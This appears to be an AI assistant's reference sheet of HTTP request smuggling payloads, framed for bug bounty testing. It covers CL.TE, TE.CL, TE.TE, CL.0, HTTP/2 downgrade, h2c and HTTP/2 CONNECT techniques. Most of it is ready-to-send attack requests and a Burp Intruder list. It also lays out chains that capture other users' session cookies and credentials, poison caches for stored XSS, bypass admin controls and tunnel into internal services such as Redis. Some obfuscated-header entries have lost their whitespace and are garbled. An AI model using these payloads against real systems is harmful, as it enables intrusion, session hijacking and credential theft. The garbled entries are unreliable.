Here is the **HTTP Request Smuggling payload, test-case, and bypass reference** in English, using the same grouped plain-text format as the previous lists. Replace `TARGET`, `COLLABORATOR_DOMAIN`, and `ATTACKER` with your own values. The `payload-box` repository alone holds **732+ unique smuggling payloads** across CL.TE, TE.CL, TE.TE, HTTP/2 desync, cache poisoning, and session hijacking categories, pre-formatted for Burp Intruder.

**Core rule before testing:** a single timing anomaly or one odd status code is **not** a finding. PortSwigger's methodology ties delay and response differences to **how the next request is processed** — one timeout or 404 by itself does not prove the vulnerability. The real confirmation is **reproducible cross-request contamination**: your poisoned prefix must alter the *victim's* next response. Also note that **HTTP/2 downgrade remains the dominant vector for critical-severity smuggling bugs** — Basecamp paid $7,500 and Cloudflare paid $6,000/$3,100 for H2 downgrade variants.


## 1. CL.TE — Front-End Uses Content-Length, Back-End Uses Transfer-Encoding

The front-end reads only `Content-Length` bytes; the back-end honours `Transfer-Encoding: chunked` and parses the remainder as a new request. The `0\r\n\r\n` terminates the first request for the back-end, and everything after becomes the smuggled request.

**Classic CL.TE probe:**

```http
POST / HTTP/1.1
Host: TARGET
Content-Length: 13
Transfer-Encoding: chunked

0

SMUGGLED
```

The back-end sees `SMUGGLED` as the start of the next request.

**CL.TE with a full smuggled request (access-control bypass):**

```http
POST /home HTTP/1.1
Host: TARGET
Content-Type: application/x-www-form-urlencoded
Content-Length: 62
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
Host: TARGET
Foo: xGET /home HTTP/1.1
Host: TARGET
```

The front-end sees two `/home` requests; the back-end sees `/home` and `/admin`.

**CL.TE — GPOST lab (front-end only allows GET/POST):**

```http
POST / HTTP/1.1
Host: TARGET
Content-Length: 6
Transfer-Encoding: chunked

0

G
```

The back-end prepends `G` to the next request, producing `GPOST / HTTP/1.1` and an `Unrecognized method GPOST` error — the lab confirmation signal.

**CL.TE time-based detection (large CL, 0-chunk TE):**

```http
POST / HTTP/1.1
Host: TARGET
Content-Length: 4
Transfer-Encoding: chunked

1
A
Q
```

Send twice on the same connection. The back-end waits for the promised CL bytes, causing a ~30-second delay on the second request.

**CL.TE differential response probe:**

```http
POST / HTTP/1.1
Host: TARGET
Content-Length: 44
Transfer-Encoding: chunked

0

GET /404 HTTP/1.1
X-Ignore: X
```

A `404` response means the smuggled request was processed.

Source: payload-box CL.TE section; PortSwigger access-control bypass example; CL.TE lab GPOST confirmation; payload-box time-based and differential probes.


## 2. TE.CL — Front-End Uses Transfer-Encoding, Back-End Uses Content-Length

The front-end parses chunked encoding and forwards the whole stream; the back-end trusts `Content-Length` and stops reading early, leaving the remainder in the buffer for the next request.

**Classic TE.CL probe:**

```http
POST / HTTP/1.1
Host: TARGET
Content-Length: 3
Transfer-Encoding: chunked

8
SMUGGLED
0
```

The back-end reads only `Content-Length: 3` bytes, leaving the smuggled bytes in the buffer.

**TE.CL with a full smuggled request:**

```http
POST / HTTP/1.1
Host: TARGET
Content-Length: 45
Transfer-Encoding: chunked

c
GPOST / HTTP/1.1
Host: TARGET
Content-Length: 15

x=1
0
```

The `c` chunk declares 12 bytes; the back-end's CL stops at 45, leaving `GPOST / HTTP/1.1...` for the next request.

**TE.CL detection with a non-existent path:**

```http
POST / HTTP/1.1
Host: TARGET
Content-Length: 4
Transfer-Encoding: chunked

5c
GPOST /404 HTTP/1.1
...
0
```

The smuggled `/404` request should produce a 404 response if TE.CL applies.

Source: payload-box TE.CL section; Vigil TE.CL payload; PortSwigger TE.CL lab pattern.


## 3. TE.TE — Obfuscating Transfer-Encoding When Both Servers Support It

Both servers support `Transfer-Encoding`, but one can be tricked into **ignoring** it through malformed headers. The front-end and back-end then disagree on whether chunked parsing is in effect.

**TE.TE obfuscation variants (payload-box list):**

```text
Transfer-Encoding: chunked      (extra leading space)
Transfer-Encoding: chunked      (trailing space)
Transfer-Encoding: chunked      (case variation, e.g. Chunked)
Transfer-Encoding : chunked     (space before colon)
Transfer-Encoding:[tab]chunked  (tab character)
Transfer-Encoding: xchunked
Transfer-Encoding: chunked, identity
Transfer-Encoding: chunked
Transfer-Encoding: x
Transfer-Encoding: chunk
Transfer-Encoding\n: chunked    (newline before colon)
X: X\nTransfer-Encoding: chunked  (header injection)
```

Source: payload-box TE.TE common obfuscation techniques; Vigil TE.TE list with the same header mutations.

**TE.TE probe using duplicate headers:**

```http
POST / HTTP/1.1
Host: TARGET
Transfer-Encoding: chunked
Transfer-Encoding: x

0

GET /404 HTTP/1.1
X: Y
```

One server processes the first `chunked`, the other sees `x` and ignores chunked, falling back to `Content-Length` or treating the body as raw bytes.

**TE.TE with truncated value:**

```http
Transfer-Encoding: chunk
```

Some parsers match the prefix `chunk` and treat it as chunked; others reject it as invalid and ignore the header.


## 4. CL.0 and TE.0 — The Back-End Ignores the Body-Length Header

**CL.0:** the back-end ignores `Content-Length` (treats it as 0) while the front-end parses it normally. The front-end forwards the body, but the back-end responds immediately and treats the body as the start of the next request.

**CL.0 probe:**

```http
POST / HTTP/1.1
Host: TARGET
Content-Length: 0
Transfer-Encoding: chunked

GET /admin HTTP/1.1
Host: TARGET
```

The back-end ignores CL and treats `GET /admin` as a new request.

**CL.0 against a static-resource endpoint:**

```http
POST /resources/images/logo.png HTTP/1.1
Host: TARGET
Content-Length: 34

GET /admin/delete?user=carlos HTTP/1.1
```

Static endpoints often answer immediately without reading the body — the classic CL.0 trigger surface.

**TE.0:** the back-end ignores `Transfer-Encoding` entirely while the front-end parses chunked. A critical Bugcrowd report found TE.0 affecting **thousands of Google Cloud websites**.

Source: WSTG CL.0 identification; HackTricks CL.0/TE.0 scenarios; Bugcrowd TE.0 research; PortSwigger CL.0 lab.


## 5. Pause-Based Desync (Server-Side and Client-Side)

Instead of relying on header parsing differences, **promise a body and then wait**. The back-end's read timeout fires before the front-end's, so the back-end responds early and treats the delayed body bytes as a new request.

**Three conditions for pause-based desync:**

```text
1. Front-end streams bytes to the back-end without buffering the whole request
2. Back-end's read timeout fires before the front-end's
3. Connection stays open during the pause
```

**Apache 60s default is the canonical case** — the front-end keeps the connection open for 60 seconds while the back-end times out and responds early.

**Turbo Intruder pause configuration:**

```text
pauseTime=20000
pauseBefore=-41
pauseMarker=[ 'GET' ]
concurrentConnections=1
requestsPerConnection=100
pipeline=False
```

**Server-side pause-based lab flow:** send the headers with a large promised `Content-Length`, pause after `\r\n\r\n`, let the back-end time out, then send the smuggled request. PortSwigger's lab uses a **61-second pause** after the header terminator.

Source: PortSwigger pause-based desync lab and research; redcat CL.0 + pause-based reference; Turbo Intruder arguments.


## 6. HTTP/2 Downgrade Smuggling — H2.CL and H2.TE

When the front-end speaks HTTP/2 but downgrades to HTTP/1.1 toward the back-end, **H2 frame boundaries can disagree with CL/TE headers** in the downgraded request.

### 6a. H2.CL

The client sends an H2 POST with `content-length: 0` but a DATA frame containing a smuggled request. The front-end trusts the H2 frame boundary and forwards the whole DATA frame; the back-end trusts `content-length: 0` and treats the remainder as a new request.

**H2.CL byte-level payload:**

```http
:method: POST
:path: /
:authority: target.example
content-type: application/x-www-form-urlencoded
content-length: 0

GET /admin HTTP/1.1
Host: target.example
```

**H2.CL confirmation:** send `content-length: 0` with a smuggled prefix `G`, then a normal `GET /`. If the back-end sees `GGET / HTTP/1.1`, it returns 405 or an error — confirmed.

### 6b. H2.TE

HTTP/2 forbids `transfer-encoding`, but some proxies **do not strip it** when downgrading. The back-end sees `transfer-encoding: chunked` and uses chunked parsing while the front-end used H2 frame boundaries.

**H2.TE payload:**

```http
:method: POST
:path: /
:authority: target.example
transfer-encoding: chunked

0

GET /admin HTTP/1.1
Host: target.example
```

### 6c. H2.CL capture (Elbandito CTF pattern)

```http
POST / HTTP/2
Host: elbandito.thm:80
Cookie: session=<your_session>
Content-Length: 0

POST /send_message HTTP/1.1
Host: elbandito.thm:80
Cookie: session=<your_session>
Content-Type: application/x-www-form-urlencoded
Content-Length: 730

data=
```

The victim's request appends to your poison, capturing credential cookies.

Source: Cybermes H2.CL and H2.TE byte-level payloads; PortSwigger H2.CL lab; Elbandito CTF H2.CL capture; TORCH note that HTTP/2 downgrade is the dominant critical vector.


## 7. h2c Upgrade Smuggling — Bypassing Proxy ACLs

`h2c` (HTTP/2 cleartext) upgrade smuggles a raw HTTP/2 tunnel through a proxy that only inspects HTTP/1.1. This is distinct from H2 downgrade — it **upgrades** the connection to h2c to dodge front-end ACLs.

**h2c upgrade request:**

```http
GET / HTTP/1.1
Host: TARGET
Connection: Upgrade, HTTP2-Settings
Upgrade: h2c
HTTP2-Settings: AAMAAABkAAQAAP__
```

If the front-end forwards the upgrade and the back-end accepts it, subsequent HTTP/2 frames bypass HTTP/1.1-based ACLs.

Source: TORCH h2c smuggling section; HackerOne curl report on h2c; PortSwigger h2c research.


## 8. HTTP/2 CONNECT — Internal Port Scanning and Tunnelling

HTTP/2 `CONNECT` operates **per stream**, allowing multiplexed TCP tunnels through the proxy. A proxy that exposes HTTP/2 CONNECT can be turned into an **internal port scanner**.

**Open-tunnel HEADERS frame:**

```http
:method: CONNECT
:authority: 10.0.0.5:6379
```

No `:scheme` or `:path`. The proxy replies with `:status 200` for an open port, `:status 503` plus `RST_STREAM` for closed/filtered.

**Affected:** Envoy and Apache httpd with HTTP/2 CONNECT enabled. Once a tunnel returns 200, DATA frames are relayed as raw TCP — Redis, internal HTTP, databases all tunnel straight through.

**Drive it with nghttp2 or a Python h2 script** — plain `curl` will not emit a bare CONNECT with an arbitrary `:authority`.

Source: TORCH HTTP/2 CONNECT section (basis: @flomb, “Playing with HTTP/2 CONNECT”, 2025 top-10 #9).


## 9. Detection Methodology — Time-Based, Differential, and Contamination

**Time-based (CL.TE deadlock):** send the large-CL/0-chunk payload twice on one connection; the second request delays ~30 seconds.

**Differential response:** smuggle `GET /404 HTTP/1.1`; a 404 on the second response confirms processing.

**Header reflection:** smuggle a custom header `X-Smuggled-Header: test`; if it appears in logs or a reflected response, the prefix reached the back-end.

**Cross-request contamination (the real confirmation):** send a smuggled prefix followed by a normal request on the same connection. If the **victim's next response changes reproducibly**, request isolation is broken even if you have not yet classified the desync.

**False-positive guard:** pipelining alone produces delays and odd responses. Burp has a dedicated “Smuggling or pipelining?” custom action; Turbo Intruder's `requestsPerConnection` gives precise reuse control for distinguishing the two.

**Structured status codes that confirm injected bytes reached the back-end:**

```text
505 invalid HTTP version
501 unsupported Transfer-Encoding
417 invalid Expect
400 malformed Content-Length
```

Source: payload-box detection techniques; HackTricks cross-request contamination; PortSwigger methodology; structured status-code hints.


## 10. Exploitation Chains — What to Demonstrate After Confirmation

**Bypass front-end access controls:** smuggle `GET /admin` past a proxy that only allows `/home`.

**Capture other users' requests:** smuggle an incomplete POST to an endpoint that reflects body data; the victim's next request appends to your poison. The TORCH/THM walkthrough captures credentials from a contact form using a `Content-Length: 500` incomplete `query=` body.

**Web cache poisoning → stored XSS:** smuggle a request to a cached resource so the cache serves malicious content. PayPal paid **$20,000** and **$18,900** for stored XSS via cache poisoning through smuggling.

**Reveal front-end request rewriting:** smuggle a POST to `/login` with the reflected parameter last, followed by a normal request; the back-end response reveals the `X-Forwarded-For` / `X-Forwarded-Proto` headers the front-end adds.

**Response queue poisoning:** smuggle a prefix that shifts the response queue so your response is served to the next victim.

**Internal network access:** combine H2 CONNECT or smuggled requests to reach internal-only endpoints.

Source: PortSwigger access-control and request-rewriting sections; TORCH THM capture walkthrough; TORCH HackerOne bounty table.


## 11. Real Bug Bounty and CVE-Derived Payloads

**Basecamp — H2 smuggling, Critical, $7,500 (HackerOne #1211724):** HTTP/2 downgrade smuggling; listed as the canonical H2 vector.

**PayPal — stored XSS via cache poisoning, High, $20,000 (#510152) and $18,900 (#488147):** smuggling chained with cache poisoning achieved the highest bounties.

**Cloudflare — Transform Rules hex escape in `concat()`, Critical, $6,000 (#1478633); Origin Rules newlines in `host_header`, Critical, $3,100 (#1575912):** parser-level smuggling via hex/newline injection in config parameters.

**Apache Tomcat CVE-2023-45648, High, $4,660 (#2299692); CVE-2024-21733 Client-Side Desync, High, $4,660 (#2327341):** Tomcat is a recurring smuggling target.

**Pause-based desync in Apache HTTPD, High, $4,000 (#1667974):** the canonical pause-based bounty.

**CVE-2022-32213 / CVE-2022-32215 (curl) — flawed Transfer-Encoding parsing, Medium, $1,800 each:** malformed or multi-line TE headers in HTTP/1.1 still yield parser-level CVEs.

**CVE-2023-25690 — Apache mod_proxy/mod_rewrite path CRLF:** request splitting via CRLF in the rewritten path.

**Key patterns from paid reports:** HTTP/2 downgrade dominates critical severity; smuggling + cache poisoning produces the highest bounties; Apache Tomcat/HTTPD are recurring targets; malformed or duplicate TE headers in HTTP/1.1 still pay medium bounties.

Source: TORCH real-world HackerOne table (21 paid reports, 3 critical; top bounty $20,000 PayPal).


## 12. Burp Intruder Payload List — Direct Load

Load these lines into Intruder’s Simple list or use **Turbo Intruder** for timing-sensitive variants. Because smuggling requires **raw CRLF framing**, these payloads must be sent as raw HTTP bytes — do not let Intruder URL-encode the newlines. Use the **HTTP Request Smuggler** extension (PortSwigger) or **Turbo Intruder** for reliable delivery.

**Grep - Match rules:** `404 Not Found`, `Unrecognized method`, `400 Bad Request`, `505`, `501`, `417`, `COLLABORATOR`.

```text
Content-Length: 13
Transfer-Encoding: chunked

0

SMUGGLED
```

```text
Content-Length: 3
Transfer-Encoding: chunked

8
SMUGGLED
0
```

```text
Transfer-Encoding: chunked
Transfer-Encoding: x

0

GET /404 HTTP/1.1
X: Y
```

```text
Transfer-Encoding: chunked
Transfer-Encoding: chunked

0

GET /404 HTTP/1.1
X: Y
```

```text
Transfer-Encoding: chunked
Transfer-Encoding: xchunked

0

GET /404 HTTP/1.1
```

```text
Transfer-Encoding: chunked
Transfer-Encoding : chunked

0

GET /404 HTTP/1.1
```

```text
Transfer-Encoding: chunked
Transfer-Encoding:[tab]chunked

0

GET /404 HTTP/1.1
```

```text
Content-Length: 0
Transfer-Encoding: chunked

GET /admin HTTP/1.1
Host: TARGET
```

```text
Content-Length: 4
Transfer-Encoding: chunked

1
A
Q
```

```text
Content-Length: 44
Transfer-Encoding: chunked

0

GET /404 HTTP/1.1
X-Ignore: X
```

```text
Content-Length: 62
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
Host: TARGET
Foo: xGET /home HTTP/1.1
Host: TARGET
```

```text
:method: POST
:path: /
:authority: TARGET
content-length: 0

GET /admin HTTP/1.1
Host: TARGET
```

```text
:method: POST
:path: /
:authority: TARGET
transfer-encoding: chunked

0

GET /admin HTTP/1.1
Host: TARGET
```

**Intruder strategy:** first send the CL.TE time-based probe twice on one connection and measure the delay delta. If inconclusive, send the CL.TE differential probe (`GET /404`) and look for a 404. If still inconclusive, switch to TE.CL and then TE.TE obfuscation. **Do not cycle through all payloads blindly** — each stage rules out a different desync class. If the target uses HTTP/2, go straight to the H2.CL/H2.TE block. For confirmation, use Turbo Intruder with `requestsPerConnection=1` and a queued victim request, then check whether the victim's response changes.


## 13. Final Report Template

**Title**
HTTP Request Smuggling in `[endpoint]` leading to `[access-control bypass / cache poisoning / session hijacking / internal access]`

**Severity**
`[Critical / High]` — smuggling is often critical in nature because it can poison caches, hijack sessions, and bypass security controls.

**Summary**
The front-end proxy at `[infrastructure]` and the back-end server at `[backend]` disagree on how to determine request boundaries, using conflicting `Content-Length` and `Transfer-Encoding` headers. An attacker can smuggle a prefix that contaminates the next user’s request on the shared connection.

**Affected Asset**
- URL: `https://[target]/[path]`
- Desync class: `[CL.TE / TE.CL / TE.TE / CL.0 / TE.0 / H2.CL / H2.TE / pause-based]`
- Front-end: `[proxy/CDN/load balancer]`
- Back-end: `[server/framework]`
- Confirmation channel: `[time delay / differential 404 / cross-request contamination / victim response change]`

**Steps to Reproduce**
1. Send the CL.TE probe `Content-Length: 13 / Transfer-Encoding: chunked / 0 / SMUGGLED` and observe a delay on the second request.
2. Confirm with the differential probe (`GET /404`) — a 404 on the second response proves the smuggled request was processed.
3. For access-control bypass, smuggle `GET /admin HTTP/1.1` past a proxy that only allows `/home` and observe the admin response.
4. For cache poisoning, smuggle a request to a cached resource and confirm the poisoned response is served to a second user.
5. For H2 targets, send the H2.CL payload with `content-length: 0` and a smuggled `GET /admin` in the DATA frame.

**Impact**
- Bypass front-end access controls and WAF rules.
- Poison web caches with malicious content (stored XSS at scale).
- Hijack other users’ sessions and capture credentials.
- Access internal-only endpoints and services.
- Shift the response queue to serve attacker-controlled responses.

**Remediation**
- Normalize request boundaries: reject requests containing both `Content-Length` and `Transfer-Encoding`, or with malformed/duplicate TE headers.
- Disable HTTP/2 downgrade where possible, or strip `content-length` and `transfer-encoding` during downgrade.
- Do not reuse back-end connections across different front-end clients without proper isolation.
- Use a single, consistent parser on front-end and back-end; keep proxy and server software patched.
- Reject requests with obfuscated TE headers (leading/trailing space, tab, duplicate headers).
- Disable HTTP/2 CONNECT on forward-facing proxies unless required; restrict `:authority` targets.

**References**
- PortSwigger Web Security Academy: HTTP request smuggling labs (CL.TE, TE.CL, TE.TE obfuscation, CL.0, H2.CL, pause-based).
- payload-box/http-request-smuggling-payloads — 732+ Intruder-ready payloads.
- TORCH HTTP request smuggling wiki (methodology, HackerOne bounty table).
- HackerOne: #1211724 (Basecamp), #510152 / #488147 (PayPal), #1667974 (Apache pause-based).
- CVE-2023-45648, CVE-2024-21733, CVE-2022-32213, CVE-2022-32215, CVE-2023-25690.


**Sources used for this reference**
`payload-box/http-request-smuggling-payloads` (732+ payloads across CL.TE, TE.CL, TE.TE, HTTP/2, cache poisoning, session hijacking, bypass, time-based; Intruder integration and detection techniques); Vigil request-smuggling payload reference (CL.TE, TE.CL, TE.TE obfuscation, HTTP/2 downgrade); Cybermes H2_SMUGGLING_VARIANTS (H2.CL, H2.TE byte-level payloads); TORCH HTTP request smuggling wiki (methodology, H2 CONNECT, HackerOne bounty table with 21 paid reports); PortSwigger “Exploiting HTTP request smuggling” (access-control bypass, request rewriting); PortSwigger CL.0 and pause-based desync labs; WSTG CL.0 identification; Bugcrowd TE.0 research; HackTricks cross-request contamination and Turbo Intruder guidance.
